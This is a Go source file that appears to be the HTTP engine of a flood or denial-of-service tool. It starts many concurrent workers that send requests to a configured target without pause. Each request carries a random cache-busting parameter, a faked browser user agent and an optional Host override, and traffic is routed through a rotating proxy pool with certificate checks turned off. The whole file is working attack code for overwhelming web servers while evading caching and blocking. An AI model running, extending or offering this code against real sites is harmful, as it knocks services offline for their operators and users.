package engine

import (
	"bytes"
	"context"
	"crypto/tls"
	"io"
	"net"
	"net/http"
	"strconv"
	"strings"
	"time"
)

const defaultUserAgent = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36"

func (s *Session) startHTTP(ctx context.Context, cfg Config) {
	transport := &http.Transport{
		Proxy:                  proxyProvider(s.pool),
		DialContext:            (&net.Dialer{Timeout: 10 * time.Second, KeepAlive: 30 * time.Second}).DialContext,
		MaxIdleConns:           cfg.Threads * 2,
		MaxIdleConnsPerHost:    cfg.Threads * 2,
		IdleConnTimeout:        90 * time.Second,
		TLSHandshakeTimeout:    10 * time.Second,
		DisableKeepAlives:      false,
		ForceAttemptHTTP2:      false,
		TLSClientConfig:        &tls.Config{InsecureSkipVerify: true, NextProtos: []string{"http/1.1"}},
		MaxResponseHeaderBytes: 1 << 20,
	}
	client := &http.Client{
		Transport: transport,
		Timeout:   15 * time.Second,
		CheckRedirect: func(*http.Request, []*http.Request) error {
			return http.ErrUseLastResponse
		},
	}
	go func() {
		<-ctx.Done()
		transport.CloseIdleConnections()
	}()

	scheme := "http"
	if cfg.UseTLS {
		scheme = "https"
	}
	base := scheme + "://" + net.JoinHostPort(cfg.Target, strconv.Itoa(cfg.Port))
	hostHeader := cfg.HostHeader
	if hostHeader == "" {
		hostHeader = cfg.Target
	}
	ua := cfg.UserAgent
	if ua == "" {
		ua = defaultUserAgent
	}

	for i := 0; i < cfg.Threads; i++ {
		s.wg.Add(1)
		go s.httpWorker(ctx, client, cfg, base, hostHeader, ua)
	}
}

func (s *Session) httpWorker(ctx context.Context, client *http.Client, cfg Config, base, hostHeader, ua string) {
	defer s.wg.Done()
	r := newRand()
	sep := "?"
	if strings.Contains(cfg.Path, "?") {
		sep = "&"
	}

	var body []byte
	if cfg.HTTPMethod == "POST" {
		body = make([]byte, 24)
		r.Read(body)
	}

	for ctx.Err() == nil {
		if !s.lim.acquire(ctx) {
			break
		}
		target := base + cfg.Path + sep + "_=" + strconv.FormatUint(r.Uint64(), 16)
		var rd io.Reader
		if body != nil {
			rd = bytes.NewReader(body)
		}
		req, err := http.NewRequestWithContext(ctx, cfg.HTTPMethod, target, rd)
		if err != nil {
			s.stats.errors.Add(1)
			continue
		}
		req.Host = hostHeader
		req.Header.Set("User-Agent", ua)
		req.Header.Set("Accept", "*/*")
		if body != nil {
			req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
		}

		s.stats.sent.Add(1)
		s.stats.bytes.Add(uint64(len(cfg.HTTPMethod) + 1 + len(target) + 11 + len(ua) + len(hostHeader) + 64 + len(body)))

		resp, err := client.Do(req)
		if err != nil {
			if ctx.Err() != nil {
				break
			}
			s.stats.errors.Add(1)
			continue
		}
		io.Copy(io.Discard, resp.Body)
		resp.Body.Close()
	}
}
